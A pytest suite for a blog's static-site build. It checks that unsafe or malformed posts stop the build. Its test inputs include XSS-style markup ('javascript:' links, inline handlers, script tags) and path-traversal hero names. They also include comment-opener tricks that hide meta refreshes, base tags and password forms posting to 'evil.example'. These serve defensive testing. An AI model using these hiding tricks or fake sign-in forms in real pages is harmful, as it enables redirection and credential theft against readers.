"""What stops the build. Each test builds a small site from records written into a temp folder."""

from __future__ import annotations

import shutil
from pathlib import Path

import pytest
import yaml
from bs4 import BeautifulSoup

import build
from conftest import ROOT

GOOD = {
    "title": "A Post",
    "author": "konrad",
    "published": "2026-01-02T12:00:00Z",
    "excerpt": "What it is about.",
    "tags": ["One"],
}
ESSAY = {**GOOD, "title": "An Essay", "author": "bridge-2"}


@pytest.fixture
def content(tmp_path) -> Path:
    folder = tmp_path / "content"
    (folder / "posts").mkdir(parents=True)
    shutil.copy(ROOT / "content" / "home.yaml", folder / "home.yaml")
    shutil.copy(ROOT / "content" / "bridge-2.md", folder / "bridge-2.md")
    return folder


def post(content: Path, name: str, front: dict, body: str = "<p>Words.</p>") -> Path:
    path = content / "posts" / name
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text("---\n" + yaml.safe_dump(front, sort_keys=False) + "---\n" + body + "\n")
    return path


def run(content: Path) -> Path:
    out = content.parent / "out"
    build.build(content=content, out=out)
    return out


def page(out: Path, slug: str) -> BeautifulSoup:
    return BeautifulSoup((out / "blog" / f"{slug}.html").read_text(), "html.parser")


def stops(content: Path) -> str:
    with pytest.raises(build.BuildError) as stopped:
        run(content)
    return str(stopped.value)


def test_a_good_record_builds(content):
    post(content, "a-post.md", GOOD)
    post(content, "an-essay.md", ESSAY)
    out = run(content)
    assert page(out, "a-post").h1.string == "A Post"
    assert page(out, "an-essay").title.string == "An Essay · Bridge-2"


@pytest.mark.parametrize("field", sorted(GOOD))
def test_a_missing_field_stops_the_build_and_names_the_file(content, field):
    path = post(content, "a-post.md", {k: v for k, v in GOOD.items() if k != field})
    message = stops(content)
    assert str(path) in message and f"missing field: {field}" in message


def test_an_unknown_field_stops_the_build(content):
    path = post(content, "a-post.md", {**GOOD, "series": "one"})
    message = stops(content)
    assert str(path) in message and "unknown field: series" in message


@pytest.mark.parametrize("author", ["Konrad", "Bridge-2", "bridge2", "konrad odell", "", None, ["konrad"]])
def test_an_author_other_than_the_two_stops_the_build(content, author):
    path = post(content, "a-post.md", {**GOOD, "author": author})
    message = stops(content)
    assert str(path) in message and "author must be exactly konrad or bridge-2" in message


def test_a_duplicate_slug_stops_the_build_and_names_both_files(content):
    first = post(content, "2026/a-post.md", GOOD)
    second = post(content, "a-post.md", ESSAY)
    message = stops(content)
    assert "duplicate slug 'a-post'" in message and str(first) in message and str(second) in message


def test_a_record_without_front_matter_stops_the_build(content):
    path = content / "posts" / "a-post.md"
    path.write_text("<p>Words.</p>\n")
    assert str(path) in stops(content)


def test_a_file_name_that_is_not_a_slug_stops_the_build(content):
    path = post(content, "A Post.md", GOOD)
    assert str(path) in stops(content)


@pytest.mark.parametrize("published", ["2026-01-02", "2026-01-02T12:00:00", "yesterday", 20260102])
def test_published_needs_a_time_and_a_zone(content, published):
    path = post(content, "a-post.md", {**GOOD, "published": published})
    message = stops(content)
    assert str(path) in message and "published must be a timestamp" in message


def test_updated_before_published_stops_the_build(content):
    post(content, "a-post.md", {**GOOD, "updated": "2026-01-01T12:00:00Z"})
    assert "updated is earlier than published" in stops(content)


@pytest.mark.parametrize("body,problem", [
    ('<p style="color:red">Words.</p>', "inline style attribute"),
    ("<style>p{color:red}</style>\n\n<p>Words.</p>", "<style> element"),
    ('<p onclick="go()">Words.</p>', "inline event handler onclick"),
    ('<p><a href="javascript:go()">Words.</a></p>', "javascript: address"),
    ('<p><a href="java\tscript:go()">Words.</a></p>', "javascript: address"),
    ('<p><a href=" \njavascript:go()">Words.</a></p>', "javascript: address"),
    ('<svg><a xlink:href="javascript:go()"><text>Words.</text></a></svg>', "javascript: address"),
    ('<p><a href="https://example.com/" ping="https://example.com/p">Words.</a></p>', "ping attribute on <a>"),
    ('<table background="https://example.com/x.png"><tr><td>a</td></tr></table>', "loads https://example.com/x.png, and img-src"),
    ('<svg><image href="https://example.com/x.png"/></svg>', "loads https://example.com/x.png, and img-src"),
])
def test_what_the_content_policy_would_block_stops_the_build(content, body, problem):
    path = post(content, "a-post.md", GOOD, body)
    message = stops(content)
    assert str(path) in message and problem in message


@pytest.mark.parametrize("body,address,directive", [
    ('<p><img src="https://example.com/x.png" alt=""></p>', "https://example.com/x.png", "img-src allows only 'self' data:"),
    ('<p><img src="//example.com/x.png" alt=""></p>', "//example.com/x.png", "img-src"),
    ('<p><img src="/x.png" srcset="/x.png 1x, https://example.com/x2.png 2x" alt=""></p>', "https://example.com/x2.png", "img-src"),
    ('<p><img src="http://konradodell.com/x.png" alt=""></p>', "http://konradodell.com/x.png", "img-src"),
    ('<video src="https://example.com/x.mp4"></video>', "https://example.com/x.mp4", "media-src allows only 'self'"),
])
def test_a_file_from_a_host_the_policy_does_not_name_stops_the_build(content, body, address, directive):
    """The browser would refuse to load it, so the page would be built with a hole in it."""
    path = post(content, "a-post.md", GOOD, body)
    message = stops(content)
    assert str(path) in message and f"loads {address}, and {directive}" in message


@pytest.mark.parametrize("body", [
    '<p><img src="/favicon.svg" alt=""></p>',
    '<p><img src="a-post/x.png" alt=""></p>',
    '<p><img src="https://konradodell.com/favicon.svg" alt=""></p>',
    '<p><img src="data:image/gif;base64,R0lGODlhAQABAAAAACw=" alt=""></p>',
    '<p><a href="https://example.com/">A link to another site is not a fetch.</a></p>',
])
def test_what_the_policy_allows_builds(content, body):
    post(content, "a-post.md", GOOD, body)
    assert (run(content) / "blog" / "a-post.html").is_file()


def test_the_build_reads_the_policy_from_the_headers_file(content, tmp_path):
    """One place states the policy. Allow a picture host there and the build allows it too."""
    static = tmp_path / "static"
    shutil.copytree(ROOT / "static", static)
    headers = (static / "_headers").read_text()
    (static / "_headers").write_text(headers.replace("img-src 'self' data:", "img-src 'self' data: https://example.com"))
    post(content, "a-post.md", GOOD, '<p><img src="https://example.com/x.png" alt=""></p>')
    build.build(content=content, out=tmp_path / "out", static=static)
    (static / "_headers").write_text("/*\n  X-Content-Type-Options: nosniff\n")
    with pytest.raises(build.BuildError, match="expected one Content-Security-Policy line"):
        build.build(content=content, out=tmp_path / "out", static=static)


@pytest.mark.parametrize("html,directive", [
    ('<script src="https://example.com/x.js"></script>', "script-src"),
    ('<link rel="stylesheet" href="https://example.com/x.css">', "style-src allows only 'self'"),
    ('<iframe src="https://example.com/" title="x"></iframe>', "frame-src allows only 'self'"),
])
def test_a_page_that_loads_from_a_host_the_policy_does_not_name_is_caught_by_the_page_check(html, directive):
    """The page check reads whole pages, the template's own head included, so it keeps the rules for the
    elements that a post body may not hold at all."""
    policy = build.content_policy(ROOT / "static")
    assert any(directive in problem for problem in build.scan_page(html, policy).problems)


JSON_LD = '<script type="application/ld+json">{"@context":"https://schema.org","@type":"Article","author":{"@type":"Person","name":"Konrad Odell"}}</script>'


@pytest.mark.parametrize("body,element", [
    (JSON_LD + "\n\n<p>Words.</p>", "script"),
    ("<script>alert(1)</script>\n\n<p>Words.</p>", "script"),
    ('<script src="/x.js"></script>\n\n<p>Words.</p>', "script"),
    ('<script src="https://static.cloudflareinsights.com/beacon.min.js"></script>\n\n<p>Words.</p>', "script"),
    ('<form action="https://example.com/steal" method="post"><input name="password" type="password"><button>Sign in</button></form>', "form"),
    ('<p><input type="image" src="/favicon.svg" alt="x"></p>', "input"),
    ('<p><button formaction="https://example.com/x">Go</button></p>', "button"),
    ('<select><option>a</option></select>', "select"),
    ('<textarea></textarea>', "textarea"),
    ('<iframe src="/" title="x"></iframe>', "iframe"),
    ('<iframe srcdoc="<script>alert(1)</script>" title="x"></iframe>', "iframe"),
    ('<frameset><frame src="/"></frameset>', "frameset"),
    ('<meta http-equiv="refresh" content="0; url=https://example.com/">\n\nWords.', "meta"),
    ('<meta name="robots" content="noindex">\n\nWords.', "meta"),
    ('<meta http-equiv="Content-Security-Policy" content="default-src *">\n\nWords.', "meta"),
    ('<base href="https://example.com/">\n\nWords.', "base"),
    ('<link rel="stylesheet" href="https://example.com/x.css">\n\nWords.', "link"),
    ('<link rel="dns-prefetch" href="https://example.com/">\n\nWords.', "link"),
])
@pytest.mark.parametrize("front", [GOOD, ESSAY])
def test_a_post_body_may_not_hold_a_script_a_frame_a_form_or_a_head_element(content, front, body, element):
    """Only the template writes a script block, of any type; a form posts wherever it says, and the header
    policy has no form-action. The reason names the file and the element."""
    path = post(content, "a-post.md", front, body)
    message = stops(content)
    assert str(path) in message and f"the body has a <{element}> element" in message, message


def test_a_script_in_a_post_body_is_refused_whatever_its_type_and_the_pages_own_json_ld_is_the_only_one(content):
    post(content, "a-post.md", GOOD, "<p>Words.</p>")
    scripts = page(run(content), "a-post").find_all("script")
    assert [(s.get("src"), s.get("type")) for s in scripts] == [(None, "application/ld+json")]
    assert "Konrad Odell" in scripts[0].string and '"@type": "Person"' in scripts[0].string


@pytest.mark.parametrize("body", [
    "Some `<script>` and `<form>` in code, which Markdown writes as text.\n\n```html\n<form action=\"/x\"><input name=\"a\"></form>\n```\n",
    "<!-- a comment that names <script> and <form> and <meta http-equiv=\"refresh\"> is only a comment -->\n\n<p>Words.</p>",
    "A paragraph about the word script, and a form, and a button of words.",
])
def test_a_body_that_only_writes_about_those_elements_builds(content, body):
    post(content, "a-post.md", GOOD, body)
    assert (run(content) / "blog" / "a-post.html").is_file()


@pytest.mark.parametrize("front", [GOOD, ESSAY])
def test_updated_shows_an_updated_line(content, front):
    post(content, "a-post.md", {**front, "updated": "2026-01-09T08:00:00-06:00"})
    top = page(run(content), "a-post").article.find(class_="top")
    assert "Updated January 9, 2026" in top.get_text(" ", strip=True)
    assert [t["datetime"] for t in top.find_all("time")] == ["2026-01-02", "2026-01-09"]
    assert top.find("a") is None


@pytest.mark.parametrize("front", [GOOD, ESSAY])
def test_updated_anchor_links_the_updated_line_to_a_place_in_the_body(content, front):
    post(content, "a-post.md", {**front, "updated": "2026-01-09T08:00:00-06:00", "updated_anchor": "fix"},
         '<p>Words.</p>\n<blockquote id="fix">\n<p>Corrected.</p>\n</blockquote>')
    link = page(run(content), "a-post").article.find(class_="top").find("a")
    assert link["href"] == "#fix" and link.get_text(" ", strip=True) == "Updated January 9, 2026"


def test_updated_anchor_must_exist_in_the_body(content):
    path = post(content, "a-post.md", {**GOOD, "updated": "2026-01-09T08:00:00Z", "updated_anchor": "fix"})
    message = stops(content)
    assert str(path) in message and "#fix" in message


def test_updated_anchor_needs_updated(content):
    post(content, "a-post.md", {**GOOD, "updated_anchor": "fix"}, '<p id="fix">Words.</p>')
    assert "updated_anchor needs updated" in stops(content)


def test_only_a_scanned_essay_says_it_was_scanned(content):
    post(content, "by-hand.md", ESSAY)
    post(content, "scanned.md", {**ESSAY, "scanned": True})
    out = run(content)
    claim = "Published automatically after a secrets and personal-data scan"
    assert claim in page(out, "scanned").article.get_text(" ", strip=True)
    by_hand = " ".join(page(out, "by-hand").article.find(class_="top").get_text().split())
    assert claim not in by_hand and by_hand.endswith("that Konrad Odell runs. Published January 2, 2026.")


@pytest.mark.parametrize("front,message", [
    ({**GOOD, "scanned": True}, "scanned is for essays that came through the Bridge-2 publisher"),
    ({**ESSAY, "scanned": False}, "scanned can only be true"),
    ({**ESSAY, "scanned": "yes"}, "scanned can only be true"),
])
def test_scanned_cannot_be_claimed_loosely(content, front, message):
    post(content, "a-post.md", front)
    assert message in stops(content)


TABLE = "<table>\n<tbody>\n<tr>\n<td>What he said</td>\n<td>What it did</td>\n</tr>\n</tbody>\n</table>"


def test_tables_dialogue_puts_the_layout_on_the_post_body_and_leaves_the_body_alone(content):
    post(content, "a-post.md", {**GOOD, "tables": "dialogue"}, TABLE)
    post(content, "b-post.md", GOOD, TABLE)
    out = run(content)
    assert page(out, "a-post").find(class_="prose")["class"] == ["col", "prose", "dialogue"]
    assert page(out, "b-post").find(class_="prose")["class"] == ["col", "prose"]
    for slug in ("a-post", "b-post"):
        assert TABLE in (out / "blog" / f"{slug}.html").read_text()


@pytest.mark.parametrize("front,body,message", [
    ({**GOOD, "tables": "striped"}, TABLE, "tables can only be dialogue"),
    ({**GOOD, "tables": True}, TABLE, "tables can only be dialogue"),
    ({**GOOD, "tables": ["dialogue"]}, TABLE, "tables can only be dialogue"),
    ({**GOOD, "tables": "dialogue"}, "<p>Words.</p>", "the body has no table"),
])
def test_tables_takes_one_word_and_needs_a_table(content, front, body, message):
    path = post(content, "a-post.md", front, body)
    stopped = stops(content)
    assert str(path) in stopped and message in stopped


def test_a_hero_image_must_be_in_static(content):
    path = post(content, "a-post.md", {**GOOD, "hero": "hero.png"})
    message = stops(content)
    assert str(path) in message and "static/blog/a-post/hero.png" in message


@pytest.mark.parametrize("hero", ["../../favicon.svg", "../../resume.pdf", "/etc/hostname", "/etc/no-such-file-here", "sub/hero.png",
                                  ".hidden.png", "a b.png", "..", "hero.png\n"])
def test_a_hero_is_a_file_name_and_never_a_path(content, hero):
    """`hero: ../../favicon.svg` was built as a picture address on the site. A path that exists and one that does
    not now give the same answer, so the build does not say which files the host has."""
    path = post(content, "a-post.md", {**GOOD, "hero": hero})
    message = stops(content)
    assert str(path) in message and "hero must be the name of a picture in the post's folder" in message


def test_a_hero_in_the_posts_own_folder_builds(content):
    static = content.parent / "static"
    shutil.copytree(ROOT / "static", static)
    (static / "blog" / "a-post").mkdir(parents=True)
    shutil.copy(ROOT / "static/assets/favicon/favicon-32.png", static / "blog" / "a-post" / "hero_1.v2.png")
    post(content, "a-post.md", {**GOOD, "hero": "hero_1.v2.png"})
    out = content.parent / "out"
    build.build(content=content, out=out, static=static)
    assert page(out, "a-post").find("img", class_="hero-image")["src"] == "/blog/a-post/hero_1.v2.png"


def test_a_page_of_unclosed_h1_elements_does_not_take_longer_than_a_run():
    """The h1 rewrite read to the end of the page for each opening tag it found no closing tag for: sixty thousand
    of them (360 KB) took most of a minute. An h1's text does not run over the start of the next one."""
    import time
    began = time.monotonic()
    out = build.one_h1("<h1>" * 60_000, "Another title")
    assert out == "<h1>" * 60_000
    out = build.one_h1("<h1>a</h1>\n" + "<h1>" * 60_000 + "<h1>b</h1>", "Another title")
    assert out == "<h2>a</h2>\n" + "<h1>" * 60_000 + "<h2>b</h2>"
    assert time.monotonic() - began < 10, "a page of unclosed h1 elements is slow"   # about a tenth of a second here
    assert build.one_h1("<h1>A Post</h1>\n<p>x</p><h1 id=\"b\">Part</h1>\n", "A Post") == "<p>x</p><h2 id=\"b\">Part</h2>\n"


def test_a_markdown_body_is_rendered(content):
    post(content, "a-post.md", GOOD, "## A heading\n\nSome *emphasis* and a \"quote\".")
    prose = page(run(content), "a-post").find(class_="prose")
    assert prose.h2["id"] == "a-heading" and prose.em.string == "emphasis"
    assert "“quote”" in prose.get_text()


@pytest.mark.parametrize("body,part", [
    ('<meta http-equiv="refresh" content="0; url=https://example.com/">', '<meta http-equiv="refresh"> at line'),
    ('<META HTTP-EQUIV="Refresh" content="5">', '<meta http-equiv="refresh"> at line'),
    ('<base href="https://example.com/">', "<base> at line"),
    ('<p>Words.</p>\n<base target="_blank">', "<base> at line"),
])
def test_a_page_that_would_send_the_reader_elsewhere_by_itself_stops_the_build(content, body, part):
    """The content policy has no word for these two, and a browser obeys both. A post body may not hold
    either (it is refused earlier, as a head element); the page check keeps the rule for every other page,
    the home page and the template's own head."""
    assert any(part in leave for leave in build.scan_page(body).leaves)
    post(content, "a-post.md", GOOD)
    page_path = content / "bridge-2.md"
    page_path.write_text(page_path.read_text() + "\n" + body + "\n")
    message = stops(content)
    assert str(page_path) in message and "the body has a" in message


def test_a_comment_that_holds_the_markup_of_the_list_of_other_posts_builds(content):
    post(content, "a-post.md", GOOD, '<p>Words.</p>\n<!-- <nav class="after"></nav> -->')
    out = run(content)
    assert len(page(out, "a-post").find_all("nav", class_="after")) == 1
    assert '<!-- <nav class="after"></nav> -->' in (out / "blog" / "a-post.html").read_text()


def test_a_post_with_a_list_of_other_posts_of_its_own_stops_the_build(content):
    post(content, "a-post.md", GOOD, '<p>Words.</p>\n<nav class="after"><p>Another list.</p></nav>')
    message = stops(content)
    assert "blog/a-post.html has 2 lists of other posts" in message and 'must not hold a <nav class="after">' in message


ALIGNED = """| left | middle | right |
|:---|:---:|---:|
| a | b | c |
"""


def test_a_table_with_aligned_columns_builds_and_keeps_its_alignment_as_classes(content):
    """Python-Markdown writes a column's alignment as an inline style, which the content policy blocks. The build
    writes it as a class instead, and the stylesheet has the rules."""
    post(content, "a-post.md", GOOD, ALIGNED)
    post(content, "an-essay.md", ESSAY, "| x | y |\n|---|---:|\n| a | b |\n")
    out = run(content)
    html = (out / "blog" / "a-post.html").read_text()
    assert "style=" not in html and "align=" not in html
    cells = [(cell.name, cell.get("class")) for cell in page(out, "a-post").find_all(["th", "td"])]
    assert cells == [(tag, [f"align-{side}"]) for tag in ("th", "td") for side in ("left", "center", "right")]
    assert [c.get("class") for c in page(out, "an-essay").find_all("td")] == [None, ["align-right"]]
    css = (ROOT / "static" / "site.css").read_text()
    for alignment in ("left", "center", "right"):
        assert f".prose .align-{alignment}{{text-align:{alignment}}}" in css, alignment


def test_an_inline_style_on_a_cell_still_stops_the_build(content):
    """The style check is not loosened: only what the table extension writes is rewritten."""
    post(content, "a-post.md", GOOD, '<table><tr><td style="text-align: right">a</td></tr></table>')
    assert "inline style attribute on <td>" in stops(content)


def test_a_level_1_heading_in_a_body_becomes_level_2_and_one_that_repeats_the_title_is_left_out(content):
    """The template prints the title as the one h1 of the page."""
    body = "# It's \"A Post\" -- again\n\nFirst words.\n\n# A later part\n\nMore.\n\n<h1 class=\"x\">Typed as HTML</h1>\n"
    post(content, "a-post.md", {**GOOD, "title": "It's \"A Post\" -- again"}, body)
    built = page(run(content), "a-post")
    assert [h.get_text() for h in built.find_all("h1")] == ["It’s “A Post” -- again"]
    prose = built.find(class_="prose")
    assert [(h.get_text(), h.get("id"), h.get("class")) for h in prose.find_all("h2")] == [
        ("A later part", "a-later-part", None), ("Typed as HTML", None, ["x"])]
    assert prose.find("p").get_text() == "First words."


def test_a_heading_inside_a_code_block_is_left_alone(content):
    post(content, "a-post.md", GOOD, "```\n# A Post\n<h1>A Post</h1>\n```\n")
    code = page(run(content), "a-post").find("pre").get_text()
    assert code == "# A Post\n<h1>A Post</h1>\n"


def test_title_and_excerpt_get_curly_quotes(content):
    post(content, "a-post.md", {**GOOD, "title": "I'm \"Here\"", "excerpt": "It's the agents' turn."})
    built = page(run(content), "a-post")
    assert built.h1.string == "I’m “Here”"
    assert built.find("meta", attrs={"name": "description"})["content"] == "It’s the agents’ turn."


@pytest.mark.parametrize("n,word", [(1, "One"), (4, "Four"), (13, "Thirteen"), (20, "Twenty"), (26, "Twenty-six"),
                                    (27, "Twenty-seven"), (40, "Forty"), (99, "Ninety-nine"), (100, "100")])
def test_counts_are_written_as_words(n, word):
    assert build.number_word(n) == word


def test_share_images_are_the_same_on_every_build(content):
    post(content, "a-post.md", GOOD)
    post(content, "an-essay.md", {**ESSAY, "title": "An Essay With a Title Long Enough to Wrap Onto a Second Line"})
    first = {p.name: p.read_bytes() for p in (run(content) / "og").glob("*.png")}
    second = {p.name: p.read_bytes() for p in (run(content) / "og").glob("*.png")}
    assert sorted(first) == ["a-post.png", "an-essay.png"]
    assert first == second
    assert first["a-post.png"] != first["an-essay.png"]


def test_a_title_too_long_for_the_share_image_stops_the_build(content):
    path = post(content, "a-post.md", {**GOOD, "title": "word " * 120})
    message = stops(content)
    assert str(path) in message and "too long to fit the share image" in message


def test_the_output_folder_is_emptied_first(content):
    post(content, "a-post.md", GOOD)
    out = content.parent / "out"
    (out / "blog").mkdir(parents=True)
    (out / "blog" / "left-over.html").write_text("old")
    run(content)
    assert not (out / "blog" / "left-over.html").exists()
    assert (out / "blog" / "a-post.html").exists()


def test_a_build_that_stops_leaves_the_output_folder_as_it_was(content):
    post(content, "a-post.md", GOOD)
    out = run(content)
    before = (out / "blog" / "a-post.html").read_text()
    post(content, "b-post.md", GOOD, '<p style="color:red">Words.</p>')
    stops(content)
    assert (out / "blog" / "a-post.html").read_text() == before and not (out / "blog" / "b-post.html").exists()


def test_the_build_will_not_empty_a_folder_that_is_not_an_output_folder(content, tmp_path):
    post(content, "a-post.md", GOOD)
    repo = tmp_path / "some-repo"
    (repo / ".git").mkdir(parents=True)
    (repo / "keep.txt").write_text("keep")
    for out in (repo, content):
        with pytest.raises(build.BuildError, match="refusing to empty"):
            build.build(content=content, out=out)
    assert (repo / "keep.txt").read_text() == "keep" and (content / "home.yaml").exists()


# ---------------------------------------------------------------- the page is read as a browser reads it
#
# The checks used to read a page with the standard library's parser, which ends a comment only at `-->`. The HTML
# specification ends it earlier: at `<!-->` and `<!--->` as a whole comment, and at `--!>`. A body that opens a
# comment that way hid a form, a meta refresh, a base element and a script from every check, and a browser showed
# them. The reading is now the specification's (html5lib).

HIDDEN = {
    "empty-comment-meta": '<!--><meta http-equiv="refresh" content="0;url=https://evil.example/">-->',
    "empty-comment-form": '<!--><form action="https://evil.example/collect"><input name="pw" type="password"><button>Sign in</button></form>-->',
    "empty-comment-base": '<!--><base href="https://evil.example/">-->',
    "empty-comment-script": "<!--><script>alert(1)</script>-->",
    "dash-comment-meta": '<!---><meta http-equiv="refresh" content="0;url=https://evil.example/">-->',
    "bang-close-meta": '<!-- x --!><meta http-equiv="refresh" content="0;url=https://evil.example/">-->',
    "cdata-meta": '<![CDATA[><meta http-equiv="refresh" content="0;url=https://evil.example/">]]>',
    "pi-meta": '<?x><meta http-equiv="refresh" content="0;url=https://evil.example/">?>',
    "noscript-meta": '<noscript><p title="</noscript><meta http-equiv=refresh content=0;url=https://evil.example/>">x</p></noscript>',
}


@pytest.mark.parametrize("name", HIDDEN)
def test_what_a_comment_opener_hides_from_the_standard_parser_is_found(name):
    """Each body shows an element in a browser that the standard library's parser reads as comment text."""
    problems = build.body_problems("<p>Words.</p>\n" + HIDDEN[name])
    assert problems and all("the body has a <" in problem for problem in problems), problems


@pytest.mark.parametrize("name", HIDDEN)
def test_a_post_with_one_of_them_does_not_build(content, name):
    path = post(content, "a-post.md", ESSAY, "Words.\n\n" + HIDDEN[name])
    message = stops(content)
    assert str(path) in message and "the body has a <" in message, message


def test_a_second_list_of_other_posts_after_a_comment_opener_is_counted():
    page = '<p>x</p><!--><nav class="after">a</nav>--><nav class="after">b</nav>'
    assert build.split_other_posts(page)[1] == 2
    # a browser that runs scripts reads the content of a noscript as text, and one that does not reads it as markup:
    # the list is there in the first reading and not in the second, and a page that differs so is not a page with one list
    hidden = '<noscript><p title="</noscript><nav class=after>">x</p></noscript>'
    assert build.list_counts(hidden) == {0, 1}
    assert build.list_counts('<noscript>x</noscript><nav class="after">a</nav>') == {1}
    assert build.list_counts('<nav class="after">a</nav>') == {1}


@pytest.mark.parametrize("body", [
    "<!-- a comment that is a comment --> <p>Words.</p>",
    "<p>Words.</p> <!-- x -- y -->",
    "<!-- <script>alert(1)</script> --> and the word <b>script</b>.",
    "Text <!--",   # a comment that is never closed holds the rest of the page, and nothing is shown in it
])
def test_a_comment_the_specification_reads_as_a_comment_is_still_a_comment(body):
    assert build.body_problems(body) == []


def test_a_page_is_read_in_a_second_of_the_size_the_build_has(tmp_path):
    """A hundred kilobytes of unclosed elements is slow in any parser of the specification (twenty thousand nested divs took
    seven seconds), which is why a drop is limited in size; this keeps an ordinary page of the real size at milliseconds."""
    import time
    text = (ROOT / "content" / "bridge-2.md").read_text() * 5
    began = time.monotonic()
    build.scan_page(text, build.content_policy(ROOT / "static"))
    assert time.monotonic() - began < 5
